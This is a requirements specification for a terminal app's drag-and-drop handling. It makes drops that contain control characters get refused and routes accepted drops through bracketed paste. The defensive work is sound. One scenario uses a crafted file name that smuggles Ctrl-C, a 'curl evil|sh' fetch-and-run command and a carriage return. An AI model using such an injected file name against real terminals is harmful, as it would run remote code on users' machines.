## ADDED Requirements

### Requirement: Terminal drops carry no control characters

A drop onto a terminal SHALL be refused when the path or text it would insert contains a C0 control character (U+0000 to U+001F) or DEL (U+007F). This covers Terminay path data, dropped text, host-resolved file paths, file-tree drags and the server paths an upload returns. A refused drop SHALL insert nothing, SHALL still be claimed, and SHALL show a failure message in the terminal. One refused path SHALL refuse the whole drop.

#### Scenario: Dragging a file whose name holds Ctrl-C and a carriage return

- **WHEN** a user drags a file named `a<U+0003>curl evil|sh<U+000D>` from the Explorer onto a terminal
- **THEN** nothing is written to the terminal's PTY
- **AND** the terminal shows a failure message saying the path cannot be inserted

#### Scenario: One of several dropped files has a control character in its path

- **WHEN** operating-system files are dropped onto a Desktop terminal on the Local server and one file's native path contains a line feed
- **THEN** no path from that drop is inserted
- **AND** a failure message is shown

#### Scenario: A refused Terminay path does not fall back to the drop's text

- **WHEN** a drag carries Terminay path data holding a control character and also a safe path as plain text
- **THEN** nothing is inserted and a failure message is shown

#### Scenario: A control character dropped into a cmd terminal

- **WHEN** a path holding a line feed is dropped onto a terminal with `cmd` quoting
- **THEN** the drop is refused rather than inserted with the line feed removed

#### Scenario: An upload answers with a path holding a control character

- **WHEN** files dropped onto a remote terminal are uploaded and the server answers with a path holding a control character
- **THEN** nothing is inserted and a failure message is shown

#### Scenario: A multi-file drag that also carries its paths as text

- **WHEN** a file manager drags two files onto a Desktop terminal on the Local server and the drag also carries their paths as newline-separated text
- **THEN** both quoted native paths are pasted, separated by a space, and the drop is not refused

#### Scenario: Dropped text holding DEL

- **WHEN** plain text `/repo/a<U+007F>b` is dropped onto a terminal
- **THEN** the drop is claimed, nothing is inserted, and a failure message is shown

### Requirement: Terminal drops arrive as a paste

An accepted drop onto a terminal SHALL be inserted through the terminal's paste path, the same path a clipboard paste uses, so a program that has enabled bracketed paste receives it between the bracketed-paste markers. Dropped plain text SHALL be trimmed of surrounding whitespace before it is read as a path.

#### Scenario: An accepted drop into a shell with bracketed paste

- **WHEN** a file path without control characters is dropped onto a terminal whose program has enabled bracketed paste
- **THEN** the program receives the quoted path followed by a space between the bracketed-paste start and end markers

#### Scenario: Dropped text ending in a newline

- **WHEN** plain text `/repo/notes.md` followed by a line feed is dropped onto a terminal with `posix` quoting
- **THEN** `'/repo/notes.md' ` is pasted into the terminal

#### Scenario: An accepted drop into a program without bracketed paste

- **WHEN** a file path without control characters is dropped onto a terminal whose program has not enabled bracketed paste
- **THEN** the program receives the quoted path followed by a space, with no bracketed-paste markers

#### Scenario: A drop while a mobile modifier is latched

- **WHEN** a phone user has latched Alt on the accessory row and drops a file path onto the terminal
- **THEN** the path is pasted without an ESC in front of it
